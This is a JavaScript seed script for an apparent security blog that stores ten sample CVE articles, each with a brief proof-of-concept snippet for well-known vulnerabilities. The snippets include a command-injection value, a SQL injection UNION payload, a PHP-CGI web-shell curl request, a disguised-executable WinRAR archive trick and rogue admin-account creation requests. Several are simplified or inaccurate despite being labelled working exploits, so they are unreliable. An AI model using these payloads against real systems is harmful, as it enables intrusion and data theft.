// Initialize 10 POC CVE Articles
function initializePOCArticles() {
    const articles = getAllArticles();
    if (articles.length > 0) return; // Already initialized
    
    const pocArticles = [
        {
            id: generateId(),
            slug: 'cve-2023-50164-struts2-rce',
            title: 'CVE-2023-50164: Apache Struts2 RCE POC',
            content: '# CVE-2023-50164\\n\\nCritical RCE in Apache Struts2. Allows remote code execution via file upload parameter manipulation.\\n\\n## POC\\n```python\\nimport requests\\ntarget = "http://vulnerable-site.com"\\nexploit_struts2(target)\\n```',
            date: new Date(Date.now() - 86400000 * 1).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 1).toISOString(),
            summary: 'Critical RCE vulnerability in Apache Struts2 versions 2.0.0-2.5.32 and 6.0.0-6.3.0 with working POC exploit.',
            tags: ['#CVE', '#POC', '#RCE', '#Struts2'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?cybersecurity,code',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2024-21887-ivanti-vpn',
            title: 'CVE-2024-21887: Ivanti VPN Command Injection POC',
            content: '# CVE-2024-21887\\n\\nCommand injection in Ivanti Connect Secure VPN. CVSS 9.1 Critical.\\n\\n## Exploitation\\n```python\\npayload = {"host": "127.0.0.1;id > /tmp/pwned;"}\\nrequests.post(target, json=payload)\\n```',
            date: new Date(Date.now() - 86400000 * 2).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 2).toISOString(),
            summary: 'Critical command injection in Ivanti Connect Secure VPN versions 9.x and 22.x allowing authenticated RCE.',
            tags: ['#CVE', '#POC', '#VPN', '#CommandInjection'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?vpn,security',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-46604-activemq-rce',
            title: 'CVE-2023-46604: Apache ActiveMQ Deserialization RCE POC',
            content: '# CVE-2023-46604\\n\\nRCE via deserialization in Apache ActiveMQ 5.18.0-5.18.2.\\n\\n## POC\\n```java\\nObjectMessage msg = session.createObjectMessage();\\nmsg.setObject(new MaliciousPayload());\\nproducer.send(msg);\\n```',
            date: new Date(Date.now() - 86400000 * 3).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 3).toISOString(),
            summary: 'Deserialization vulnerability in Apache ActiveMQ allowing remote code execution via malicious objects.',
            tags: ['#CVE', '#POC', '#ActiveMQ', '#Deserialization'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?java,exploit',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2024-3094-xz-backdoor',
            title: 'CVE-2024-3094: XZ Utils Supply Chain Backdoor Analysis',
            content: '# CVE-2024-3094\\n\\nSophisticated backdoor in XZ Utils 5.6.0-5.6.1.\\n\\n## Detection\\n```bash\\nxz --version | grep "5.6.[01]" && echo "VULNERABLE"\\nobjdump -d liblzma.so | grep RSA\\n```',
            date: new Date(Date.now() - 86400000 * 4).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 4).toISOString(),
            summary: 'Supply chain attack targeting XZ Utils with SSH backdoor allowing unauthorized authentication bypass.',
            tags: ['#CVE', '#POC', '#SupplyChain', '#Backdoor'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?backdoor,linux',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-22515-confluence-auth-bypass',
            title: 'CVE-2023-22515: Atlassian Confluence Auth Bypass POC',
            content: '# CVE-2023-22515\\n\\nAuthentication bypass in Confluence Data Center/Server 8.0.0-8.5.3.\\n\\n## POC\\n```python\\npayload = {"username": "hacker", "password": "pwned"}\\nrequests.post(f"{target}/setup/setupadministrator.action", data=payload)\\n```',
            date: new Date(Date.now() - 86400000 * 5).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 5).toISOString(),
            summary: 'Critical authentication bypass in Atlassian Confluence allowing unauthenticated admin account creation.',
            tags: ['#CVE', '#POC', '#Confluence', '#AuthBypass'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?confluence,security',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-4966-citrix-bleed',
            title: 'CVE-2023-4966: Citrix NetScaler Bleed Session Hijacking POC',
            content: '# CVE-2023-4966 (Citrix Bleed)\\n\\nBuffer overflow in NetScaler ADC/Gateway leaking session tokens.\\n\\n## Exploitation\\n```python\\nfor i in range(100):\\n    r = session.get(f"{target}/vpns/cfg/smb.conf")\\n    tokens = extract_tokens(r.text)\\n```',
            date: new Date(Date.now() - 86400000 * 6).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 6).toISOString(),
            summary: 'Memory leak vulnerability in Citrix NetScaler allowing session token extraction and account hijacking.',
            tags: ['#CVE', '#POC', '#Citrix', '#MemoryLeak'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?citrix,network',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-34362-moveit-sqli',
            title: 'CVE-2023-34362: MOVEit Transfer SQL Injection POC',
            content: '# CVE-2023-34362\\n\\nSQL injection in MOVEit Transfer leading to data breach.\\n\\n## POC\\n```python\\npayload = {"username": "admin\\' UNION SELECT password FROM users--"}\\nrequests.post(f"{target}/moveitisapi/moveitisapi.dll", data=payload)\\n```',
            date: new Date(Date.now() - 86400000 * 7).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 7).toISOString(),
            summary: 'Critical SQL injection in MOVEit Transfer allowing unauthenticated database access and data exfiltration.',
            tags: ['#CVE', '#POC', '#SQLi', '#MOVEit'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?database,breach',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2024-4577-php-cgi-rce',
            title: 'CVE-2024-4577: PHP-CGI Argument Injection RCE POC',
            content: '# CVE-2024-4577\\n\\nArgument injection in PHP-CGI on Windows systems.\\n\\n## Exploitation\\n```bash\\ncurl "http://target/index.php?%ADd+allow_url_include%3d1" -d "<?php system($_GET[cmd]); ?>"\\n```',
            date: new Date(Date.now() - 86400000 * 8).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 8).toISOString(),
            summary: 'Critical RCE in PHP-CGI affecting Windows systems through argument injection in CGI mode.',
            tags: ['#CVE', '#POC', '#PHP', '#RCE'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?php,hacking',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-38831-winrar-rce',
            title: 'CVE-2023-38831: WinRAR Archive Code Execution POC',
            content: '# CVE-2023-38831\\n\\nCode execution via malicious RAR archives in WinRAR < 6.23.\\n\\n## Creating Exploit\\n```python\\narchive.writestr("document.pdf ", legitimate_pdf)\\narchive.writestr("document.pdf\\\\malware.exe", payload)\\n```',
            date: new Date(Date.now() - 86400000 * 9).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 9).toISOString(),
            summary: 'Remote code execution in WinRAR through specially crafted archives with hidden executables.',
            tags: ['#CVE', '#POC', '#WinRAR', '#Malware'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?archive,malware',
            views: 0,
            isDraft: false,
            language: 'en'
        },
        {
            id: generateId(),
            slug: 'cve-2023-20198-cisco-ios-xe',
            title: 'CVE-2023-20198: Cisco IOS XE Web UI Privilege Escalation POC',
            content: '# CVE-2023-20198\\n\\nZero-day privilege escalation in Cisco IOS XE Web UI.\\n\\n## POC\\n```python\\nheaders = {"Authorization": "0ff4fbf0ecffa77ce8d3852a29263e263838e9bb"}\\npayload = {"username": "hacker_admin", "privilege": "15"}\\nrequests.post(f"{target}/webui/logoutconfirm.html", json=payload, headers=headers)\\n```',
            date: new Date(Date.now() - 86400000 * 10).toISOString(),
            publishDate: new Date(Date.now() - 86400000 * 10).toISOString(),
            summary: 'Critical zero-day in Cisco IOS XE allowing unauthorized admin account creation via Web UI.',
            tags: ['#CVE', '#POC', '#Cisco', '#ZeroDay'],
            category: 'CVE Analysis',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?cisco,networking',
            views: 0,
            isDraft: false,
            language: 'en'
        }
    ];
    
    localStorage.setItem('pegasus_articles', JSON.stringify(pocArticles));
    console.log('[+] Initialized 10 POC CVE articles');
}

// Run initialization
document.addEventListener('DOMContentLoaded', () => {
    initializePOCArticles();
});
